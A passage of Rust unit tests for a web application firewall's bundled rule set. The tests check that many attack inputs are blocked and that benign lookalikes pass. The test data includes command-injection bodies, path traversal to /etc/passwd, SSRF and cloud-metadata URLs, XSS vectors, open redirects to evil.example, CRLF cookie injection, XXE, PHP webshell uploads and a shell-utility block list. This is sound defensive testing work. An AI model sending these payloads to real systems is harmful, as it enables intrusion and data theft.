                .parse()
                .expect("header value"),
        );
        for command in [
            "rev",
            "fold",
            "strings",
            "nl",
            "wc",
            "diff",
            "less",
            "more",
            "md5sum",
            "sha256sum",
            "jq",
            "file",
            "locate",
            "paste",
            "vi",
            "lua",
            "ssh",
            "fmt",
            "pr",
            "join",
            "comm",
            "diff3",
            "sdiff",
            "cmp",
            "sha1sum",
            "basenc",
            "uuencode",
            "bzcat",
            "xz",
            "zstd",
            "7z",
            "rg",
            "nano",
            "emacs",
            "java",
            "sudo",
            "chroot",
            "getcap",
            "yq",
            "iconv",
            "scp",
            "rsync",
        ] {
            let body = format!("ip=127.0.0.1;{command} /tmp/kunato-lab-agentic-canary");
            let outcome = evaluate_bundled_request_with_config(
                &config,
                Method::POST,
                "/vulnerabilities/exec/",
                &headers,
                body.as_bytes(),
            );
            assert_eq!(
                outcome
                    .blocked
                    .as_ref()
                    .map(|blocked| blocked.rule.as_str()),
                Some("shell-extended-utilities"),
                "{command} must be blocked"
            );
        }
        let outcome = evaluate_bundled_request_with_config(
            &config,
            Method::POST,
            "/vulnerabilities/exec/",
            &headers,
            b"ip=127.0.0.1;script -c 'cat /tmp/kunato-lab-agentic-canary'",
        );
        assert_eq!(
            outcome
                .blocked
                .as_ref()
                .map(|blocked| blocked.rule.as_str()),
            Some("shell-script-utility"),
            "script -c must be blocked"
        );
    }

    #[test]
    fn bundled_rules_cover_extended_utility_separators() {
        let config = config::parse(include_str!("../../rules.example.yaml"))
            .expect("example configuration must parse");
        let mut headers = HeaderMap::new();
        headers.insert(
            "content-type",
            "application/x-www-form-urlencoded"
                .parse()
                .expect("header value"),
        );
        for body in [
            "ip=127.0.0.1|rev /tmp/kunato-lab-agentic-canary",
            "ip=127.0.0.1&&rev /tmp/kunato-lab-agentic-canary",
            "ip=127.0.0.1||rev /tmp/kunato-lab-agentic-canary",
            "ip=127.0.0.1\nrev /tmp/kunato-lab-agentic-canary",
            "ip=127.0.0.1&rev /tmp/kunato-lab-agentic-canary",
            "ip=127.0.0.1$(rev /tmp/kunato-lab-agentic-canary)",
            "ip=127.0.0.1`rev /tmp/kunato-lab-agentic-canary`",
        ] {
            let outcome = evaluate_bundled_request_with_config(
                &config,
                Method::POST,
                "/vulnerabilities/exec/",
                &headers,
                body.as_bytes(),
            );
            assert_eq!(
                outcome
                    .blocked
                    .as_ref()
                    .map(|blocked| blocked.rule.as_str()),
                Some("shell-extended-utilities"),
                "{body:?} must be blocked"
            );
        }
    }

    #[test]
    fn bundled_rules_keep_extended_utility_prose_allowed() {
        for uri in [
            "/api/search?rev=1&fold=2",
            "/search?q=notes%3B+file%3Dreport.txt",
            "/docs?q=rev+fold+paste+strings+diff+utilities",
            "/vulnerabilities/fi/?page=usr/share/common-licenses/GPL-3",
            "/download?file=var/reports/2026.pdf",
        ] {
            assert!(bundled_rule(uri).is_none(), "{uri} must pass");
        }

        let mut headers = HeaderMap::new();
        headers.insert(
            "content-type",
            "application/x-www-form-urlencoded"
                .parse()
                .expect("header value"),
        );
        let outcome = evaluate_bundled_request(
            Method::POST,
            "/feedback",
            &headers,
            b"message=The+rev+utility+reverses+text.",
        );
        assert!(outcome.blocked.is_none(), "utility prose must pass");
    }

    #[test]
    fn bundled_rules_cover_expanded_absolute_system_paths() {
        for (uri, rule) in [
            (
                "/vulnerabilities/fi/?page=/usr/share/common-licenses/GPL-3",
                "absolute-system-path-parameter",
            ),
            (
                "/vulnerabilities/fi/?page=/usr/local/etc/php.ini",
                "absolute-system-path-parameter",
            ),
            (
                "/vulnerabilities/fi/?page=/var/cache/app/data",
                "absolute-system-path-parameter",
            ),
            (
                "/vulnerabilities/fi/?page=/home/web/.env",
                "absolute-home-include-parameter",
            ),
            (
                "/vulnerabilities/fi/?page=/media/data/app",
                "absolute-home-include-parameter",
            ),
        ] {
            assert_eq!(bundled_rule(uri).as_deref(), Some(rule), "{uri}");
        }
        for uri in [
            "/vulnerabilities/fi/?page=usr/share/common-licenses/GPL-3",
            "/vulnerabilities/fi/?page=/about/team",
            "/download?file=var/reports/2026.pdf",
            "/api/sessions?path=/home/user/site/index.html",
            "/api/sessions?path=/media/movies",
        ] {
            assert!(bundled_rule(uri).is_none(), "{uri} must pass");
        }
    }

    #[test]
    fn bundled_response_rules_block_php_mysql_sql_errors() {
        let config = config::parse(include_str!("../../rules.example.yaml"))
            .expect("example configuration must parse");
        for body in [
            b"<br /><b>Fatal error</b>:  Uncaught mysqli_sql_exception: XPATH syntax error: '~CANARY-8e10b125fc7e47de97b91...' in /var/www/html/vulnerabilities/sqli/source/low.php:11".as_slice(),
            b"Fatal error: Uncaught PDOException: SQLSTATE[HY000]: General error in /app/db.php:7".as_slice(),
        ] {
            let outcome =
                evaluate_bundled_response(&config, "/vulnerabilities/sqli/", body);
            assert_eq!(
                outcome
                    .blocked
                    .expect("a database error response must be blocked")
                    .rule,
                "sql-error-message",
                "{body:?}"
            );
        }

        let outcome = evaluate_bundled_response(
            &config,
            "/docs/sql",
            b"<p>XPATH syntax reference and MySQL error handling guide</p>",
        );
        assert!(outcome.blocked.is_none(), "documentation prose must pass");
    }

    #[test]
    fn bundled_response_rules_block_password_hash_fields() {
        let config = config::parse(include_str!("../../rules.example.yaml"))
            .expect("example configuration must parse");
        let method = Method::GET;
        let uri: Uri = "/api/v1/user".parse().expect("valid URI");
        let headers = HeaderMap::new();
        let view = RequestView::new(
            &method,
            &uri,
            &headers,
            b"",
            "198.51.100.9".parse().expect("valid IP"),
        );
        let response_headers = HeaderMap::new();
        let response = ResponseView::new(
            StatusCode::OK,
            &response_headers,
            br#"[{"id":1,"name":"tony","password":"1c8bfe8f801d79745c4631d09fff36c82aa37fc4cce4fc946683d7b336b63032"}]"#,
            false,
        );
        let outcome = evaluate_response(&config, &view, &response);
        assert_eq!(
            outcome
                .blocked
                .expect("a serialized password hash must be blocked")
                .rule,
            "password-hash-field"
        );

        let response = ResponseView::new(
            StatusCode::OK,
            &response_headers,
            br#"{"password":"secret"}"#,
            false,
        );
        assert!(
            evaluate_response(&config, &view, &response)
                .blocked
                .is_none()
        );
    }

    #[test]
    fn bundled_parameter_pollution_tolerates_intervening_parameters() {
        assert_eq!(
            bundled_rule("/p?role=user&a=1&b=2&role=admin").as_deref(),
            Some("duplicate-role-parameter")
        );
    }

    #[test]
    fn bundled_rules_cover_comment_terminated_strings() {
        let mut form = HeaderMap::new();
        form.insert(
            "content-type",
            "application/x-www-form-urlencoded"
                .parse()
                .expect("header value"),
        );
        for body in [b"q=admin'--".as_slice(), b"q=admin%27%23".as_slice()] {
            let outcome = evaluate_bundled_request(Method::POST, "/search", &form, body);
            assert_eq!(
                outcome
                    .blocked
                    .expect("comment-terminated string must be blocked")
                    .rule,
                "comment-terminated-string"
            );
        }
        for uri in ["/p?id=1%27--", "/p?id=1%27%23"] {
            assert_eq!(
                bundled_rule(uri).as_deref(),
                Some("comment-terminated-string"),
                "{uri} must be blocked"
            );
        }
        let mut cookies = HeaderMap::new();
        cookies.insert("cookie", "session=admin'--".parse().expect("header value"));
        let outcome = evaluate_bundled_request(Method::GET, "/", &cookies, b"");
        assert_eq!(
            outcome.blocked.expect("cookie tail must be blocked").rule,
            "comment-terminated-string"
        );
        for uri in [
            "/p?q=O%27Brien",
            "/p?q=it%27s%20--%20fine",
            "/p?q=%22--port%22",
            "/p?q=%22%23fff%22",
        ] {
            assert!(bundled_rule(uri).is_none(), "{uri} must keep passing");
        }
    }

    #[test]
    fn bundled_rules_cover_static_file_and_bare_ssrf_variants() {
        for (uri, rule) in [
            ("/.env/", "credentials-and-config"),
            ("/.env%20", "credentials-and-config"),
            ("/backup.zip", "backup-archives"),
            ("/server-status", "apache-status-endpoints"),
            ("/fetch?url=localhost", "bare-internal-host-value"),
            ("/fetch?url=127.0.0.1:22", "bare-internal-host-value"),
            ("/fetch?url=0x7f000001", "bare-encoded-address-value"),
            ("/fetch?url=file:/tmp/data", "file-scheme"),
        ] {
            assert_eq!(bundled_rule(uri).as_deref(), Some(rule), "{uri}");
        }
        assert!(
            bundled_rule("/.env%5C").is_some(),
            "a backslash separator must be blocked by some rule"
        );
        let mut form = HeaderMap::new();
        form.insert(
            "content-type",
            "application/x-www-form-urlencoded"
                .parse()
                .expect("header value"),
        );
        let outcome = evaluate_bundled_request(Method::POST, "/fetch", &form, b"url=localhost");
        assert_eq!(
            outcome.blocked.expect("form body URL").rule,
            "bare-internal-host-value"
        );
        for uri in [
            "/download/report.zip",
            "/assets/backup-guide.html",
            "/server-status-guide",
            "/search?q=localhost",
            "/api/docs?url=https://example.com/",
            "/docs/.environment",
            "/api/backups",
        ] {
            assert!(bundled_rule(uri).is_none(), "{uri} must keep passing");
        }
    }

    #[test]
    fn bundled_rules_cover_new_event_handlers_and_short_ssrf_names() {
        for uri in [
            "/?q=%3Cvideo%20src=x%20onloadstart=alert(1)%3E",
            "/?q=%3Cbody%20onload=alert(1)%3E",
        ] {
            assert_eq!(
                bundled_rule(uri).as_deref(),
                Some("event-handlers"),
                "{uri}"
            );
        }
        assert_eq!(
            bundled_rule("/?q=%3Cvideo%20src=x%20oncustomthing=alert(1)%3E").as_deref(),
            Some("tag-event-handlers")
        );
        for uri in ["/?u=localhost", "/?u=127.0.0.1:22"] {
            assert_eq!(
                bundled_rule(uri).as_deref(),
                Some("bare-internal-host-value"),
                "{uri}"
            );
        }
        assert_eq!(
            bundled_rule("/?u=file:/tmp/data").as_deref(),
            Some("file-scheme")
        );
        let mut form = HeaderMap::new();
        form.insert(
            "content-type",
            "application/x-www-form-urlencoded"
                .parse()
                .expect("header value"),
        );
        let outcome = evaluate_bundled_request(Method::POST, "/proxy", &form, b"u=localhost");
        assert_eq!(
            outcome.blocked.expect("short name body").rule,
            "bare-internal-host-value"
        );
        for uri in [
            "/search?q=localhost",
            "/search?q=online%3Dtrue",
            "/search?q=%3Cp%3Eonline%3Dtrue%3C%2Fp%3E",
            "/?u=https://example.com/",
        ] {
            assert!(bundled_rule(uri).is_none(), "{uri} must keep passing");
        }
        let mut cookies = HeaderMap::new();
        cookies.insert(
            "cookie",
            "status=1; online=true".parse().expect("header value"),
        );
        let outcome = evaluate_bundled_request(Method::GET, "/", &cookies, b"");
        assert!(
            outcome.blocked.is_none(),
            "an online cookie must keep passing"
        );
    }

    #[test]
    fn bundled_rules_cover_svg_and_focus_event_handlers() {
        for uri in [
            "/p?q=%3Canimate%20onbegin%3Dalert(1)%3E",
            "/p?q=%3Cinput%20onfocusin%3Dalert(1)%3E",
        ] {
            assert_eq!(
                bundled_rule(uri).as_deref(),
                Some("event-handlers"),
                "{uri}"
            );
        }
    }

    #[test]
    fn bundled_ssrf_rules_cover_userinfo_and_trailing_dot() {
        assert_eq!(
            bundled_rule("/p?url=http://evil@127.0.0.1/").as_deref(),
            Some("internal-addresses")
        );
        assert_eq!(
            bundled_rule("/p?url=http://localhost./").as_deref(),
            Some("single-label-host")
        );
        assert_eq!(
            bundled_rule("/fetch?url=http:%5C%5Clocalhost%5Cx").as_deref(),
            Some("internal-addresses")
        );
        assert_eq!(
            bundled_rule("/fetch?url=%5C%5Clocalhost%5Cx").as_deref(),
            Some("protocol-relative-internal")
        );
        let mut json = HeaderMap::new();
        json.insert(
            "content-type",
            "application/json".parse().expect("header value"),
        );
        for (body, expected) in [
            (
                br#"{"url":"127.0.0.\u002531"}"#.as_slice(),
                "bare-internal-host-value",
            ),
            (
                br#"{"url":"\u00256cocalhost"}"#.as_slice(),
                "bare-internal-host-value",
            ),
            (br#"{"url":"\u002566ile:/"}"#.as_slice(), "file-scheme"),
            (
                br#"{"url":"\u002567opher:"}"#.as_slice(),
                "bare-internal-scheme-value",
            ),
            (
                br#"{"url":"0x7f000001"}"#.as_slice(),
                "bare-encoded-address-value",
            ),
        ] {
            let outcome = evaluate_bundled_request(Method::POST, "/fetch", &json, body);
            assert_eq!(
                outcome.blocked.as_ref().map(|b| b.rule.as_str()),
                Some(expected),
                "{}",
                String::from_utf8_lossy(body)
            );
        }
        for benign in [
            br#"{"note":"localhost"}"#.as_slice(),
            br#"{"text":"see url: localhost"}"#.as_slice(),
            br#"{"next":"1767225600","target":123456789}"#.as_slice(),
        ] {
            let outcome = evaluate_bundled_request(Method::POST, "/api/notes", &json, benign);
            assert!(
                outcome.blocked.is_none(),
                "{} must keep passing",
                String::from_utf8_lossy(benign)
            );
        }
        assert!(
            bundled_rule("/p?url=http://example.com/path").is_none(),
            "public URLs must keep passing"
        );
    }

    #[test]
    fn bundled_xxe_rule_covers_external_doctypes() {
        for body in [
            b"<!DOCTYPE foo SYSTEM \"http://198.51.100.7/x.dtd\"><foo>&xxe;</foo>".as_slice(),
            b"<!DOCTYPE foo PUBLIC \"-//X//EN\" \"http://198.51.100.7/x.dtd\"><foo/>".as_slice(),
            b"<!doctype foo\nSYSTEM \"http://198.51.100.7/x.dtd\"><foo/>".as_slice(),
        ] {
            let outcome = evaluate_bundled_request(Method::POST, "/xml", &HeaderMap::new(), body);
            assert_eq!(
                outcome.blocked.expect("external DTD must be blocked").rule,
                "doctype-and-entity"
            );
        }
        let outcome = evaluate_bundled_request(
            Method::POST,
            "/xml",
            &HeaderMap::new(),
            b"<!DOCTYPE html><html><body>ok</body></html>",
        );
        assert!(
            outcome.blocked.is_none(),
            "a plain HTML5 doctype must keep passing"
        );
    }

    #[test]
    fn bundled_jwt_rule_covers_whitespace_variants() {
        assert_eq!(
            bundled_rule("/p?jwt=eyAiYWxnIjoibm9uZSJ9.eyJzdWIiOiJhZG1pbiJ9.").as_deref(),
            Some("none-algorithm")
        );
    }

    #[test]
    fn bundled_upload_rules_cover_patch() {
        let mut headers = HeaderMap::new();
        headers.insert(
            "content-type",
            "multipart/form-data; boundary=X"
                .parse()
                .expect("header value"),
        );
        let body = b"--X\r\nContent-Disposition: form-data; name=\"f\"; filename=\"shell.php\"\r\n\r\n<?php echo 1; ?>\r\n--X--\r\n";
        let outcome = evaluate_bundled_request(Method::PATCH, "/upload", &headers, body);
        assert_eq!(
            outcome.blocked.expect("PATCH upload").rule,
            "executable-filenames"
        );
    }

    #[test]
    fn bundled_upload_rules_match_rfc5987_filenames() {
        let mut headers = HeaderMap::new();
        headers.insert(
            "content-type",
            "multipart/form-data; boundary=X"
                .parse()
                .expect("header value"),
        );
        let body = b"--X\r\nContent-Disposition: form-data; name=\"f\"; filename*=UTF-8''.%68taccess\r\n\r\nAddType application/x-httpd-php .jpg\r\n--X--\r\n";
        let outcome = evaluate_bundled_request(Method::POST, "/upload", &headers, body);
        assert_eq!(
            outcome.blocked.expect("rfc5987 upload").rule,
            "server-config-filenames"
        );
    }

    #[test]
    fn bundled_duplicate_json_key_rules_cover_nested_objects() {
        let mut headers = HeaderMap::new();
        headers.insert(
            "content-type",
            "application/json".parse().expect("header value"),
        );

        let outcome = evaluate_bundled_request(
            Method::POST,
            "/api",
            &headers,
            br#"{"role":"user","n":{},"role":"admin"}"#,
        );
        assert_eq!(
            outcome.blocked.expect("duplicate key").rule,
            "duplicate-role-json-key"
        );

        let outcome = evaluate_bundled_request(
            Method::POST,
            "/api",
            &headers,
            br#"{"role":"user","admin":false}"#,
        );
        assert!(outcome.blocked.is_none(), "distinct keys must pass");
    }

    #[test]
    fn bundled_xss_rules_cover_obfuscated_javascript_uri_and_bracket_dom_sinks() {
        for uri in [
            "/search?q=%3Ca%20href%3D%22java%26%239%3Bscript%3Aalert(1)%22%3Ex%3C/a%3E",
            "/search?q=java%26%239script%3Aalert(1)",
            "/search?q=java%26Tab%3Bscript%3Aalert(1)",
            "/redirect?next=java%09script:alert(1)",
            "/search?q=vb%09script:msgbox(1)",
        ] {
            assert_eq!(
                bundled_rule(uri).as_deref(),
                Some("javascript-uri"),
                "{uri}"
            );
        }
        for uri in [
            "/search?q=document%5B%27cookie%27%5D",
            "/search?q=document%5B%22domain%22%5D",
            "/search?q=window%5B%27location%27%5D",
        ] {
            assert_eq!(bundled_rule(uri).as_deref(), Some("dom-sinks"), "{uri}");
        }
        for benign in [
            "/search?q=java+script%3A+guide",
            "/search?q=document%5B%27title%27%5D",
            "/search?q=window%5B%27innerWidth%27%5D",
        ] {
            assert!(bundled_rule(benign).is_none(), "{benign} must keep passing");
        }
    }

    #[test]
    fn bundled_open_redirect_rules_cover_slashless_urls_cookies_and_crlf() {
        for uri in [
            "/redirect?next=https:evil.example",
            "/redirect?next=http:172.23.0.3:9999/victim",
            "/redirect?goto=ftps:files.attacker.test/payload",
            "/login?FORWARD_URL=https://evil.example",
            "/login?noSuchEntryRedirect=%2F%2Fevil.example",
            "/login?forward_url=https:evil.example",
        ] {
            assert_eq!(
                bundled_rule(uri).as_deref(),
                Some("redirect-parameter-url"),
                "{uri}"
            );
        }

        let mut json = HeaderMap::new();
        json.insert(
            "content-type",
            "application/json".parse().expect("header value"),
        );
        let outcome = evaluate_bundled_request(
            Method::POST,
            "/redirect",
            &json,
            br#"{"next":"https:evil.example"}"#,
        );
        assert_eq!(
            outcome.blocked.as_ref().map(|b| b.rule.as_str()),
            Some("redirect-parameter-url")
        );

        let outcome = evaluate_bundled_request(
            Method::POST,
            "/redirect",
            &json,
            br#"{"next":"/ok\u000d\u000aSet-Cookie: session=admin"}"#,
        );
        assert_eq!(
            outcome.blocked.as_ref().map(|b| b.rule.as_str()),
            Some("redirect-parameter-crlf")
        );

        let mut form = HeaderMap::new();
        form.insert(
            "content-type",
            "application/x-www-form-urlencoded"
                .parse()
                .expect("header value"),
        );
        let outcome = evaluate_bundled_request(
            Method::POST,
            "/redirect",
            &form,
            b"next=%2Fok%0d%0aSet-Cookie%3A+session%3Dadmin",
        );
        assert_eq!(
            outcome.blocked.as_ref().map(|b| b.rule.as_str()),
            Some("redirect-parameter-crlf")
        );

        let mut cookie = HeaderMap::new();
        cookie.insert(
            "cookie",
            "a=1;next=https:evil.example".parse().expect("header value"),
        );
        let outcome = evaluate_bundled_request(Method::GET, "/login", &cookie, b"");
        assert_eq!(
            outcome.blocked.as_ref().map(|b| b.rule.as_str()),
            Some("redirect-parameter-url")
        );

        for (method, uri, headers, body) in [
            (
                Method::GET,
                "/redirect?next=/dashboard",
                HeaderMap::new(),
                b"".as_slice(),
            ),
            (
                Method::GET,
                "/redirect?next=https_guide",
                HeaderMap::new(),
                b"".as_slice(),
            ),
            (
                Method::POST,
                "/redirect",
                json.clone(),
                b"{\n  \"next\": \"/home\",\n  \"user\": \"alice\"\n}".as_slice(),
            ),
            (
                Method::POST,
                "/api/notes",
                json,
                br#"{"text":"see https:evil.example in docs"}"#.as_slice(),
            ),
            (
                Method::GET,
                "/login?forward_url=/dashboard",
                HeaderMap::new(),
                b"".as_slice(),
            ),
            (
                Method::GET,
                "/login?noSuchEntryRedirect=/home",
                HeaderMap::new(),
                b"".as_slice(),
            ),
        ] {
            let outcome = evaluate_bundled_request(method, uri, &headers, body);
            assert!(outcome.blocked.is_none(), "{uri} must keep passing");
        }
    }

    #[test]
    fn bundled_grails_accept_version_traversal_is_blocked() {
        let mut headers = HeaderMap::new();
        headers.insert("accept-version", "1.0".parse().expect("header value"));
        let outcome = evaluate_bundled_request(Method::GET, "/book/1", &headers, b"");
        assert!(outcome.blocked.is_none(), "normal Accept-Version must pass");

        for value in [
            "../../../../etc/passwd",
            "%2e%2e%2fviews%2fsecret",
            "classpath:secret",
        ] {
            let mut headers = HeaderMap::new();
            headers.insert("accept-version", value.parse().expect("header value"));
            let outcome = evaluate_bundled_request(Method::GET, "/book/1", &headers, b"");
            assert_eq!(
                outcome.blocked.as_ref().map(|b| b.rule.as_str()),
                Some("grails-accept-version-traversal"),
                "{value}"
            );
        }
    }

    #[test]
    fn bundled_upload_rules_cover_json_filenames_get_queries_and_php_tags() {
        let mut json = HeaderMap::new();
        json.insert(
            "content-type",
            "application/json".parse().expect("header value"),
        );
        for body in [
            br#"{"filename":"shell.php"}"#.as_slice(),
            br#"{"fileName":"shell.py"}"#.as_slice(),
            br#"{"filename":"shell.php.jpg"}"#.as_slice(),
            br#"{"filename":".htaccess"}"#.as_slice(),
        ] {
            let outcome = evaluate_bundled_request(Method::POST, "/upload", &json, body);
            assert_eq!(
                outcome.blocked.as_ref().map(|b| b.rule.as_str()),
                Some("json-executable-filenames"),
                "{}",
                String::from_utf8_lossy(body)
            );
        }

        for uri in [
            "/upload?filename=shell.php",
            "/upload?filename=shell.PHP",
            "/upload?filename=shell.py",
            "/uploads?filename=run.sh",
        ] {
            assert_eq!(
                bundled_rule(uri).as_deref(),
                Some("upload-path-query-executable-filenames"),
                "{uri}"
            );
        }

        let mut form = HeaderMap::new();
        form.insert(
            "content-type",
            "application/x-www-form-urlencoded"
                .parse()
                .expect("header value"),
        );
        for body in [
            b"filename=img.png&content=%3C%3Fphp+system%28%24_GET%5Bc%5D%29%3B+%3F%3E".as_slice(),
            b"data=<?php echo 1; ?>".as_slice(),
            b"data=<?PHP echo 1; ?>".as_slice(),
            b"data=<?=system($_GET[c])?>".as_slice(),
        ] {
            let outcome = evaluate_bundled_request(Method::POST, "/upload", &form, body);
            assert_eq!(
                outcome.blocked.as_ref().map(|b| b.rule.as_str()),
                Some("upload-php-code-tag"),
                "{}",
                String::from_utf8_lossy(body)
            );
        }

        assert_eq!(
            bundled_rule("/search?q=%3C%3Fphp+system%28%24_GET%5Bc%5D%29%3B%3F%3E").as_deref(),
            Some("php-webshell-payload")
        );

        for (method, uri, headers, body) in [
            (
                Method::GET,
                "/download?filename=index.php",
                HeaderMap::new(),
                b"".as_slice(),
            ),
            (
                Method::GET,
                "/upload?filename=photo.jpg",
                HeaderMap::new(),
                b"".as_slice(),
            ),
            (
                Method::POST,
                "/api/upload",
                json.clone(),
                br#"{"filename":"app.rb","note":"backup"}"#.as_slice(),
            ),
            (
                Method::POST,
                "/baser/api/admin/bc-theme-file/theme_files/edit.json",
                json,
                br#"{"fullpath":"layout%2Fdefault.php","contents":"<?php echo 1; ?>"}"#.as_slice(),
            ),
        ] {
            let outcome = evaluate_bundled_request(method, uri, &headers, body);
            assert!(outcome.blocked.is_none(), "{uri} must keep passing");
        }
    }

    #[test]
    fn bundled_cross_category_hardening_blocks_bypass_variants_and_preserves_benign() {
        let mut json = HeaderMap::new();
        json.insert(
            "content-type",
            "application/json".parse().expect("header value"),
        );
        let mut form = HeaderMap::new();
        form.insert(
            "content-type",
            "application/x-www-form-urlencoded"
                .parse()
                .expect("header value"),
        );
        let mut plain = HeaderMap::new();
        plain.insert("content-type", "text/plain".parse().expect("header value"));

        for (method, uri, headers, body, expected_rule) in [
            (
                Method::POST,
                "/comment",
                plain.clone(),
                b"%26%23x3c%3Bscript%26%23x3e%3Balert(1)".as_slice(),
                "script-tags",
            ),
            (
                Method::GET,
                "/search?q=%26LT%3Bscript%26GT%3Balert(1)",
                HeaderMap::new(),
                b"".as_slice(),
                "script-tags",
            ),
            (
                Method::GET,
                "/search?q=%26%23106avascript:alert(1)",
                HeaderMap::new(),
                b"".as_slice(),
                "javascript-uri",
            ),
            (
                Method::GET,
                "/search?q=da%09ta:text/html,%3Cb%3Ehi%3C/b%3E",
                HeaderMap::new(),
                b"".as_slice(),
                "data-html-uri",
            ),
            (
                Method::GET,
                "/search?q=%3Cdiv/onbeforematch=alert(1)%3E",
                HeaderMap::new(),
                b"".as_slice(),
                "tag-event-handlers",
            ),
            (
                Method::GET,
                "/search?q=document%5B%60cookie%60%5D",
                HeaderMap::new(),
                b"".as_slice(),
                "dom-sinks",
            ),
            (
                Method::POST,
                "/api/merge",
                json.clone(),
                br#"{"expr":"constructor['prototype']['isAdmin']=true"}"#.as_slice(),
                "pollution-paths",
            ),
            (
                Method::GET,
                "/fetch?url=http:127.0.0.1/admin",
                HeaderMap::new(),
                b"".as_slice(),
                "internal-addresses",
            ),
            (
                Method::GET,
                "/fetch?url=http://169.254.%09169.254/latest/meta-data/",
                HeaderMap::new(),
                b"".as_slice(),
                "metadata-endpoints",
            ),
            (
                Method::GET,
                "/fetch?q=file:/tmp/secret",
                HeaderMap::new(),
                b"".as_slice(),
                "file-scheme",
            ),
            (
                Method::POST,
                "/redirect",
                json.clone(),
                br#"{"next":" https://evil.example"}"#.as_slice(),
                "redirect-parameter-url",
            ),
            (
                Method::POST,
                "/oauth",
                json.clone(),
                br#"{"redirect_uri":"/cb\u000d\u000aSet-Cookie: session=admin"}"#.as_slice(),
                "redirect-parameter-crlf",
            ),
            (
                Method::GET,
                "/view?page=https:evil.example/shell.php",
                HeaderMap::new(),
                b"".as_slice(),
                "remote-url-include-parameter",
            ),
            (
                Method::POST,
                "/api/auth/check",
                json.clone(),
                br#"{"username":"admin'--","password":"x"}"#.as_slice(),
                "comment-terminated-string",
            ),
            (
                Method::POST,
                "/api/auth/check",
                json.clone(),
                br#"{"username":"*","password":"*"}"#.as_slice(),
                "credential-wildcard",
            ),
            (
                Method::POST,
                "/api/settings",
                json.clone(),
                br#"{"auto_prepend_file":"/tmp/shell.php"}"#.as_slice(),
                "php-ini-directives",
            ),
            (
                Method::POST,
                "/upload",
                json.clone(),
                br#"{"filename":"evil.jar"}"#.as_slice(),
                "json-executable-filenames",
            ),
            (
                Method::POST,
                "/upload",
                form.clone(),
                b"data=%3C%25+out.print(1)%3B+%25%3E".as_slice(),
                "upload-server-script-tag",
            ),
        ] {
            let outcome = evaluate_bundled_request(method, uri, &headers, body);
            assert_eq!(
                outcome.blocked.as_ref().map(|b| b.rule.as_str()),
                Some(expected_rule),
                "{uri} / {}",
                String::from_utf8_lossy(body)
            );
        }

        // Top-level Cookie pairs must match parameter-scoped signatures.
        for (method, uri, cookie_val, expected_rule) in [
            (Method::GET, "/item", "id=1>0", "numeric-comparison"),
            (
                Method::POST,
                "/api/auth/check",
                "username=*",
                "credential-wildcard",
            ),
            (
                Method::GET,
                "/download",
                "file=..",
                "bare-dot-dot-parameter",
            ),
        ] {
            let mut headers = HeaderMap::new();
            headers.insert("cookie", cookie_val.parse().expect("header value"));
            let outcome = evaluate_bundled_request(method, uri, &headers, b"");
            assert_eq!(
                outcome.blocked.as_ref().map(|b| b.rule.as_str()),
                Some(expected_rule),
                "Cookie: {cookie_val}"
            );
        }

        // login-throttle now covers PUT and PATCH as well as POST.
        let config = config::parse(include_str!("../../rules.example.yaml"))
            .expect("example configuration must parse");
        let login_rule = config
            .categories
            .iter()
            .find(|c| c.name == "login-throttle")
            .and_then(|c| c.rules.iter().find(|r| r.name == "login-attempts"))
            .expect("login-attempts rule");
        let headers = HeaderMap::new();
        let uri: http::Uri = "/login".parse().expect("uri");
        for method in [Method::POST, Method::PUT, Method::PATCH] {
            let view = RequestView::new(
                &method,
                &uri,
                &headers,
                b"",
                "198.51.100.10".parse().expect("ip"),
            );
            assert!(
                login_rule.matcher.matches(&view),
                "{method} /login must match login-attempts"
            );
        }
        let get_view = RequestView::new(
            &Method::GET,
            &uri,
            &headers,
            b"",
            "198.51.100.10".parse().expect("ip"),
        );
        assert!(
            !login_rule.matcher.matches(&get_view),
            "GET /login page view must not consume login-throttle budget"
        );

        // Benign near-misses must keep passing.
        for (method, uri, headers, body) in [
            (
                Method::GET,
                "/search?q=see+http%3Aguide+and+file%3A+readme",
                HeaderMap::new(),
                b"".as_slice(),
            ),
            (
                Method::POST,
                "/api/cli",
                json.clone(),
                br#"{"args":["git","checkout","--","README.md"]}"#.as_slice(),
            ),
            (
                Method::POST,
                "/api/auth/check",
                json.clone(),
                br#"{"username":"alice","password":"p*ssword1"}"#.as_slice(),
            ),
            (
                Method::POST,
                "/api/settings",
                json,
                br#"{"allow_url_include":false}"#.as_slice(),
            ),
            (
                Method::POST,
                "/style",
                form,
                b"css=body{background:url(/static/bg.png)}".as_slice(),
            ),
        ] {
            let outcome = evaluate_bundled_request(method, uri, &headers, body);
            assert!(outcome.blocked.is_none(), "{uri} must keep passing");
        }
    }

    #[test]
    fn bundled_rules_and_decoders_stop_control_character_normalization_bypasses() {
        for (uri, expected_rule) in [
            (
                "/search?q=%3Cimg%20src%3Dx%20onerror%01%3Dalert(1)%3E",
                "event-handlers",
            ),
            (
                "/search?q=%3Cimg%20src%3Dx%20onerror%7f%3Dalert(1)%3E",
                "event-handlers",
            ),
            (
                "/search?q=%3Cimg%01src%3Dx%01oncustom%01%3D1%3E",
                "tag-event-handlers",
            ),
            (
                "/search?q=%3Cimg%20src%3Dx%20onerr%01or%3Dalert(1)%3E",
                "event-handlers",
            ),
            (
                "/search?q=%3Cimg%20src%3Dx%20onerror%26%231%3B%3Dalert(1)%3E",
                "event-handlers",
            ),
            (
                "/search?q=%3C%01script%3Ealert(1)%3C/script%3E",
                "script-tags",
            ),
            ("/search?q=%3Cscr%01ipt%3Ealert(1)", "script-tags"),
            (
                "/search?q=%3Cset%20attributeName%01%3Donerror%3E",
                "svg-smil-event-handlers",
            ),
            ("/items?id=1%20UNION%01SELECT%201", "union-select"),
            ("/items?id=1%20UNI%01ON%20SEL%01ECT%201", "union-select"),
            ("/search?q=plain%01probe", "control-characters-in-query"),
            ("/search?q=plain%2501probe", "control-characters-in-query"),
            (
                "/search?q=plain%26%231%3Bprobe",
                "control-characters-in-query",
            ),
        ] {
            assert_eq!(
                bundled_rule(uri).as_deref(),
                Some(expected_rule),
                "{uri} must be blocked by {expected_rule}"
            );
        }

        let mut json = HeaderMap::new();
        json.insert(
            "content-type",
            "application/json".parse().expect("header value"),
        );
        for (body, expected_rule) in [
            (
                br#"{"q":"<img src=x onerror\u0001=alert(1)>"}"#.as_slice(),
                "event-handlers",
            ),
            (
                br#"{"q":"<scr\u0002ipt>alert(1)</script>"}"#.as_slice(),
                "script-tags",
            ),
        ] {
            let outcome = evaluate_bundled_request(Method::POST, "/search", &json, body);
            assert_eq!(
                outcome.blocked.as_ref().map(|b| b.rule.as_str()),
                Some(expected_rule),
                "{}",
